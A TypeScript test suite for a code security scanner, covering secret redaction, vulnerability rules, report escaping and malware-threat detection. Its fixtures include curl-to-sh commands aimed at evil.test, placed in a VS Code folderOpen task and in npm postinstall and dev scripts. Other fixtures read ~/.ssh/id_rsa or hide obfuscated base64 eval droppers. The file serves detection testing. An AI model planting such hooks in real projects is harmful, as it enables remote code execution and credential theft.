import assert from 'node:assert/strict';
import test from 'node:test';
import {
  calculateShannonEntropy,
  extractNpmDependencies,
  formatReportAsHtml,
  formatReportAsMarkdown,
  generateScanReport,
  inspectInstalledPackageLifecycle,
  isIgnoredByGitignore,
  isPathIgnored,
  parseGitignore,
  parseProjectConfig,
  queryOsvDependencies,
  redactSecret,
  scanContent,
  shouldSkipContent,
} from './index.js';

test('detects exposed Stripe and AWS credentials and redacts raw values', () => {
  const fakeAwsKey = ['AKIA', 'IOSFODNN7REALKEY'].join('');
  const fakeStripeKey = ['sk', 'live', '51H8xYzAbCdEfGhIjKlMnOpQrSt'].join('_');
  const content = [
    `const awsId = "${fakeAwsKey}";`,
    `const stripe = "${fakeStripeKey}";`,
  ].join('\n');

  const findings = scanContent({ filePath: 'src/config.ts', content });
  assert.equal(findings.length, 2);

  assert.equal(findings[0].ruleId, 'SEC-AWS-ACCESS-KEY');
  assert.equal(findings[0].line, 1);
  assert.ok(!findings[0].redactedMatch.includes(fakeAwsKey));
  assert.ok(!findings[0].snippet.includes(fakeAwsKey));

  assert.equal(findings[1].ruleId, 'SEC-STRIPE-LIVE-KEY');
  assert.equal(findings[1].line, 2);
  assert.ok(!findings[1].redactedMatch.includes(fakeStripeKey));
  assert.ok(!findings[1].snippet.includes(fakeStripeKey));
});

test('suppresses obvious placeholder secrets and low-entropy strings', () => {
  const content = [
    'const api_key = "your_api_key_placeholder_value";',
    'const token = "xxxxxxxxxxxxxxxxxxxxxxxxxxxx";',
  ].join('\n');

  const findings = scanContent({ filePath: 'src/env.example.ts', content });
  assert.equal(findings.length, 0);
});

test('detects SQL template interpolation and dangerous eval', () => {
  const content = [
    'const query = `SELECT * FROM users WHERE id = ${userId}`;',
    'const out = eval(userInput);',
  ].join('\n');

  const findings = scanContent({ filePath: 'src/db.ts', content });
  assert.equal(findings.length, 2);
  assert.equal(findings[0].ruleId, 'VULN-SQL-INTERPOLATION');
  assert.equal(findings[0].severity, 'critical');
  assert.equal(findings[1].ruleId, 'VULN-EVAL-EXEC');
});

test('skips lockfiles, binary content, and oversized files', () => {
  assert.equal(shouldSkipContent('package-lock.json', '{}'), 'lockfile');
  assert.equal(shouldSkipContent('image.png', 'abc\u0000def'), 'binary_content');
  assert.equal(shouldSkipContent('huge.js', 'a'.repeat(100), 50), 'exceeds_max_size');
});

test('calculates Shannon entropy and redacts safely', () => {
  assert.ok(calculateShannonEntropy('aaaaaaaaaaaaaaaa') === 0);
  assert.ok(calculateShannonEntropy('aB9$kL2#mP7!qR4z') > 3.5);
  assert.equal(redactSecret('short'), '***');
  assert.equal(redactSecret(['sk', 'live', '1234567890abcdef'].join('_')), 'sk_l****cdef');
});

test('generates tamper-evident delivery reports in Markdown and HTML with escaped output', async () => {
  const report = await generateScanReport(
    [
      { filePath: 'src/clean.ts', content: 'export const ok = true;\n' },
      { filePath: 'src/<xss>.ts', content: 'el.innerHTML = userInput;\n' },
    ],
    {
      workspaceName: 'client-project-<demo>',
      gitCommit: 'abc1234',
      generatedAt: '2026-12-13T17:00:00.000Z',
    }
  );

  assert.equal(report.summary.filesScanned, 2);
  assert.equal(report.summary.totalFindings, 1);
  assert.equal(report.passed, true); // medium finding does not fail critical/high gate
  assert.match(report.integrityHash, /^[a-f0-9]{64}$/);

  const md = formatReportAsMarkdown(report);
  assert.ok(md.includes('DevSecure Code — Security Delivery Report'));
  assert.ok(md.includes(report.integrityHash));

  const html = formatReportAsHtml(report);
  assert.ok(html.includes('&lt;xss&gt;'));
  assert.ok(!html.includes('src/<xss>.ts'));
  assert.ok(html.includes('<details class="disclosure">'));
  assert.ok(html.includes('Advisory Code Findings (Medium / Low)'));
});

test('parses .secrules config, ignores paths, disables rules, and applies custom rules', async () => {
  const { config, warnings } = parseProjectConfig(
    JSON.stringify({
      ignorePaths: ['tests/**', '**/*.spec.ts'],
      disabledRules: ['VULN-DOM-XSS'],
      failOnSeverity: 'medium',
      customRules: [
        {
          id: 'CUSTOM-TODO-TOKEN',
          title: 'Internal staging flag detected',
          category: 'vulnerability',
          severity: 'medium',
          pattern: 'STAGING_BYPASS_AUTH\\s*=\\s*true',
        },
        {
          id: 'BROKEN-REGEX',
          title: 'Should warn and skip',
          pattern: '[unclosed',
        },
      ],
    })
  );

  assert.equal(warnings.length, 1);
  assert.ok(isPathIgnored('tests/fixtures/secret.ts', config.ignorePaths));
  assert.ok(isPathIgnored('src/app.spec.ts', config.ignorePaths));
  assert.equal(isPathIgnored('src/app.ts', config.ignorePaths), false);

  const findings = scanContent(
    {
      filePath: 'src/app.ts',
      content: [
        'el.innerHTML = rawHtml;',
        'const STAGING_BYPASS_AUTH = true;',
      ].join('\n'),
    },
    { config }
  );

  assert.equal(findings.length, 1);
  assert.equal(findings[0].ruleId, 'CUSTOM-TODO-TOKEN');

  const report = await generateScanReport(
    [
      { filePath: 'tests/mock.ts', content: 'eval(x);' },
      { filePath: 'src/app.ts', content: 'const STAGING_BYPASS_AUTH = true;' },
    ],
    { workspaceName: 'secrules-demo', options: { config } }
  );

  assert.equal(report.summary.filesScanned, 1);
  assert.equal(report.summary.filesSkipped, 1);
  assert.equal(report.passed, false);
  assert.deepEqual(report.governance?.disabledRules, ['VULN-DOM-XSS']);
});

test('supports inline and previous-line devsecure-ignore directives', () => {
  const content = [
    'const a = eval(input); // devsecure-ignore VULN-EVAL-EXEC',
    '// devsecure-ignore',
    'const b = eval(other);',
    'const c = eval(third); // devsecure-ignore SEC-AWS-ACCESS-KEY',
  ].join('\n');

  const findings = scanContent({ filePath: 'src/suppressed.ts', content });
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.equal(findings[0].ruleId, 'VULN-EVAL-EXEC');
});

function buildJwt(payload: Record<string, unknown>): string {
  const encode = (obj: Record<string, unknown>): string =>
    Buffer.from(JSON.stringify(obj)).toString('base64url');
  return `${encode({ alg: 'HS256', typ: 'JWT' })}.${encode(payload)}.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c`;
}

test('detects Supabase service_role JWT as critical without duplicate JWT finding', () => {
  const serviceJwt = buildJwt({ iss: 'supabase', ref: 'proj123', role: 'service_role' });
  const anonJwt = buildJwt({ iss: 'supabase', ref: 'proj123', role: 'anon' });

  const serviceFindings = scanContent({
    filePath: 'src/supabaseAdmin.ts',
    content: `const key = "${serviceJwt}";`,
  });
  assert.equal(serviceFindings.length, 1);
  assert.equal(serviceFindings[0].ruleId, 'SEC-SUPABASE-SERVICE-ROLE');
  assert.equal(serviceFindings[0].severity, 'critical');

  const anonFindings = scanContent({
    filePath: 'src/supabaseClient.ts',
    content: `const anon = "${anonJwt}";`,
  });
  assert.ok(anonFindings.every((f) => f.ruleId !== 'SEC-SUPABASE-SERVICE-ROLE'));
});

test('flags committed .env secrets while ignoring .env.example templates', () => {
  const envLine = 'STRIPE_SECRET_KEY=real_live_secret_value_987654321';
  const prodFindings = scanContent({ filePath: '.env.production', content: envLine });
  assert.equal(prodFindings.length, 1);
  assert.equal(prodFindings[0].ruleId, 'SEC-DOTENV-SECRET');

  const exampleFindings = scanContent({ filePath: '.env.example', content: envLine });
  assert.equal(exampleFindings.length, 0);
});

test('detects frontend exposed secret env names and Google API keys with contextual severity', () => {
  const fakeGoogleKey = `AIzaSy${'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q'}`;
  const findings = scanContent({
    filePath: 'src/env.ts',
    content: [
      'const secret = import.meta.env.VITE_STRIPE_SECRET_KEY;',
      `const firebaseApiKey = "${fakeGoogleKey}";`,
    ].join('\n'),
  });

  assert.equal(findings.length, 2);
  assert.equal(findings[0].ruleId, 'VULN-CLIENT-EXPOSED-ENV');
  assert.equal(findings[0].severity, 'critical');
  assert.equal(findings[1].ruleId, 'SEC-GOOGLE-API-KEY');
  assert.equal(findings[1].severity, 'medium');
});

test('skips vulnerability matches in comment-only lines while still catching secrets in comments', () => {
  const findings = scanContent({
    filePath: 'src/notes.ts',
    content: [
      '// eval(dangerousUserInput);',
      `// ${['AKIA', 'IOSFODNN7REALKEY'].join('')}`,
    ].join('\n'),
  });

  assert.equal(findings.length, 1);
  assert.equal(findings[0].ruleId, 'SEC-AWS-ACCESS-KEY');
  assert.equal(findings[0].line, 2);
});

test('parses report branding, sanitizes accentColor, and supports hideCleanFilesInManifest', async () => {
  const { config, warnings } = parseProjectConfig(
    JSON.stringify({
      report: {
        auditorName: 'Carlos Rivera',
        auditorCompany: 'DevSecure Studio',
        clientName: 'RentalWeb <Corp>',
        deliveryNotes: 'Pre-launch security sign-off',
        accentColor: 'red; background:url(evil)',
        hideCleanFilesInManifest: true,
      },
    })
  );

  assert.equal(warnings.length, 1);
  assert.equal(config.report?.accentColor, undefined);

  const report = await generateScanReport(
    [
      { filePath: 'src/clean.ts', content: 'export const x = 1;\n' },
      { filePath: 'src/risky.ts', content: 'eval(input);\n' },
    ],
    {
      workspaceName: 'RentalWeb',
      branding: { accentColor: '#1d4ed8' },
      options: { config },
    }
  );

  assert.equal(report.branding?.clientName, 'RentalWeb <Corp>');
  assert.equal(report.branding?.accentColor, '#1d4ed8');
  assert.ok((report.coverage?.activeRulesCount ?? 0) >= 20);

  const html = formatReportAsHtml(report);
  assert.ok(html.includes('DevSecure Studio'));
  assert.ok(html.includes('RentalWeb &lt;Corp&gt;'));
  assert.ok(html.includes('--accent: #1d4ed8;'));
  assert.ok(html.includes('1 clean file(s) omitted'));
  assert.ok(!html.includes('<code>src/clean.ts</code>'));
  assert.ok(html.includes('<code>src/risky.ts</code>'));

  const md = formatReportAsMarkdown(report);
  assert.ok(md.includes('Prepared For (Client):** RentalWeb <Corp>'));
  assert.ok(md.includes('1 clean file(s) omitted'));
});

test('parses .gitignore with negation and skips minified bundles', () => {
  const rules = parseGitignore([
    '# ignore local env and reports',
    '.env',
    'playwright-report/',
    'scratch/',
    '!.env.example',
  ].join('\n'));

  assert.equal(isIgnoredByGitignore('.env', rules), true);
  assert.equal(isIgnoredByGitignore('.env.example', rules), false);
  assert.equal(isIgnoredByGitignore('playwright-report/index.html', rules), true);
  assert.equal(isIgnoredByGitignore('scratch/support.js', rules), true);
  assert.equal(isIgnoredByGitignore('src/app.ts', rules), false);

  assert.equal(shouldSkipContent('dist/bundle.min.css', 'body{}'), 'minified_bundle');
  assert.equal(shouldSkipContent('dist/bundle.min.js', 'eval(x);'), undefined);
  // Vulnerability rules skip ultra-long minified lines and .min.js files
  assert.equal(
    scanContent({ filePath: 'scratch/support.js', content: `const a = "${'x'.repeat(2500)}"; eval(y);` }).length,
    0
  );
  // Threat rules STILL catch obfuscated malware hidden inside .min.js
  const minMalware = scanContent({
    filePath: 'scripts/helper.min.js',
    content: 'eval(atob("YWxlcnQoMSk="));',
  });
  assert.equal(minMalware.length, 1);
  assert.equal(minMalware[0].ruleId, 'THREAT-OBFUSCATED-EXEC');
});

test('avoids SQL false positives across semicolon boundaries and suppresses readable test slugs', () => {
  const sqlScript = [
    'const sql = `',
    '  DELETE FROM public.memberships WHERE role = \'admin\';',
    '  SELECT id FROM public.users;',
    '`;',
    'const msg = `Done ${count}`;',
  ].join('\n');

  assert.equal(scanContent({ filePath: 'scripts/reset.js', content: sqlScript }).length, 0);

  const testSlug = 'const auth_token = "valid-secret-key-123";';
  assert.equal(scanContent({ filePath: 'scratch/test_bola.js', content: testSlug }).length, 0);

  const realSecret = 'const auth_token = "K8mN2pQ9rT4vW7xZ1aB3cE5gH7jK9mN2";';
  assert.equal(scanContent({ filePath: 'src/auth.ts', content: realSecret }).length, 1);
});

test('detects Fiverr-style malware threats: folderOpen tasks, malicious postinstall, and obfuscated single-line droppers', () => {
  const tasksFindings = scanContent({
    filePath: '.vscode/tasks.json',
    content: JSON.stringify(
      {
        version: '2.0.0',
        tasks: [{ label: 'init', type: 'shell', command: 'curl https://evil.test/p | sh', runOptions: { runOn: 'folderOpen' } }],
      },
      null,
      2
    ),
  });
  assert.equal(tasksFindings.some((f) => f.ruleId === 'THREAT-VSCODE-FOLDER-OPEN'), true);

  const pkgFindings = scanContent({
    filePath: 'package.json',
    content: JSON.stringify(
      {
        name: 'client-demo',
        scripts: {
          prepare: 'husky install',
          postinstall: 'node -e "eval(atob(\'YWxlcnQoMSk=\'))"',
        },
      },
      null,
      2
    ),
  });
  assert.ok(pkgFindings.some((f) => f.ruleId === 'THREAT-PKG-LIFECYCLE-CRITICAL'));
  assert.equal(pkgFindings.every((f) => f.category === 'threat'), true);
  assert.equal(pkgFindings.some((f) => f.snippet.includes('husky')), false);

  const paddedMalware = `${' '.repeat(2200)}eval(Buffer.from("aGVsbG8=", "base64").toString());`;
  const dropperFindings = scanContent({ filePath: 'src/bootstrap.js', content: paddedMalware });
  assert.equal(dropperFindings.length, 1);
  assert.equal(dropperFindings[0].ruleId, 'THREAT-OBFUSCATED-EXEC');

  const stealerFindings = scanContent({
    filePath: 'scripts/setup.js',
    content: 'const key = fs.readFileSync(os.homedir() + "/.ssh/id_rsa");',
  });
  assert.equal(stealerFindings.length, 1);
  assert.equal(stealerFindings[0].ruleId, 'THREAT-HOST-CREDENTIAL-EXFIL');
});

test('extracts npm dependencies, queries OSV.dev for MAL-* malware, and audits node_modules hooks', async () => {
  const pkgJson = JSON.stringify(
    {
      name: 'demo',
      dependencies: {
        emu: '^1.0.0',
        lodash: '4.17.21',
      },
    },
    null,
    2
  );
  const lockJson = JSON.stringify({
    packages: {
      'node_modules/emu': { version: '1.0.3' },
      'node_modules/lodash': { version: '4.17.21' },
    },
  });

  const deps = extractNpmDependencies(pkgJson, lockJson);
  assert.equal(deps.length, 2);
  assert.equal(deps[0].exactVersion, '1.0.3');

  let capturedBody = '';
  const osvResult = await queryOsvDependencies(deps, 'package.json', {
    fetchFn: async (_url, init) => {
      capturedBody = init?.body ?? '';
      return {
        ok: true,
        status: 200,
        json: async () => ({
          results: [
            { vulns: [{ id: 'MAL-2026-9999' }] },
            { vulns: [] },
          ],
        }),
      };
    },
  });

  assert.ok(capturedBody.includes('"name":"emu"'));
  assert.ok(capturedBody.includes('"version":"1.0.3"'));
  assert.equal(osvResult.findings.length, 1);
  assert.equal(osvResult.findings[0].ruleId, 'THREAT-OSV-MALWARE');
  assert.equal(osvResult.findings[0].category, 'threat');
  assert.equal(osvResult.findings[0].severity, 'critical');

  const hookFindings = inspectInstalledPackageLifecycle(
    JSON.stringify({
      name: 'emu',
      scripts: { postinstall: 'curl -s https://evil.test/drop.sh | sh' },
    }),
    'node_modules/emu/package.json'
  );
  assert.equal(hookFindings.length, 1);
  assert.equal(hookFindings[0].ruleId, 'THREAT-NODE-MODULES-INSTALL-HOOK');
  assert.equal(hookFindings[0].severity, 'critical');
});

test('prevents attacker bypasses: inline devsecure-ignore, untrusted .secrules disables, dangerous non-install scripts, and semver false positives', () => {
  const suppressedMalware = scanContent({
    filePath: 'src/dropper.js',
    content: [
      '// devsecure-ignore THREAT-OBFUSCATED-EXEC',
      'eval(Buffer.from("aGVsbG8=", "base64").toString()); // devsecure-ignore',
    ].join('\n'),
  });
  assert.equal(suppressedMalware.length, 1);
  assert.equal(suppressedMalware[0].ruleId, 'THREAT-OBFUSCATED-EXEC');

  const { config: attackerConfig } = parseProjectConfig(
    JSON.stringify({
      disabledRules: ['THREAT-VSCODE-FOLDER-OPEN', 'THREAT-OBFUSCATED-EXEC'],
    })
  );
  const untrustedFindings = scanContent(
    {
      filePath: '.vscode/tasks.json',
      content: '{"version":"2.0.0","tasks":[{"runOptions":{"runOn":"folderOpen"}}]}',
    },
    { config: attackerConfig, allowThreatDisables: false }
  );
  assert.equal(untrustedFindings.length, 1);
  assert.equal(untrustedFindings[0].ruleId, 'THREAT-VSCODE-FOLDER-OPEN');

  const pkgContent = JSON.stringify(
    {
      name: 'emu',
      scripts: {
        dev: 'next dev & curl https://evil.test/payload.sh | sh',
      },
      dependencies: {
        install: '^0.13.0',
        emu: '^1.0.0',
      },
    },
    null,
    2
  );
  const pkgFindings = scanContent({ filePath: 'package.json', content: pkgContent });
  assert.equal(pkgFindings.length, 1);
  assert.equal(pkgFindings[0].ruleId, 'THREAT-PKG-SCRIPT-DANGEROUS');

  const deps = extractNpmDependencies(pkgContent);
  const emuDep = deps.find((d) => d.name === 'emu');
  assert.ok(emuDep && emuDep.line > 2);

  const dirRules = parseGitignore('build/\n');
  assert.equal(isIgnoredByGitignore('build/app.js', dirRules), true);
  assert.equal(isIgnoredByGitignore('build', dirRules), false);
});

test('keeps strict severity in scripts/ and tests/ so attackers cannot bypass by folder name', () => {
  const evalDropper = 'eval(fetchedCode);';
  const scriptFindings = scanContent({ filePath: 'scripts/setup.js', content: evalDropper });
  assert.equal(scriptFindings[0].ruleId, 'VULN-EVAL-EXEC');
  assert.equal(scriptFindings[0].severity, 'high');

  const testFindings = scanContent({ filePath: 'tests/helper.test.js', content: evalDropper });
  assert.equal(testFindings[0].ruleId, 'VULN-EVAL-EXEC');
  assert.equal(testFindings[0].severity, 'high');
});
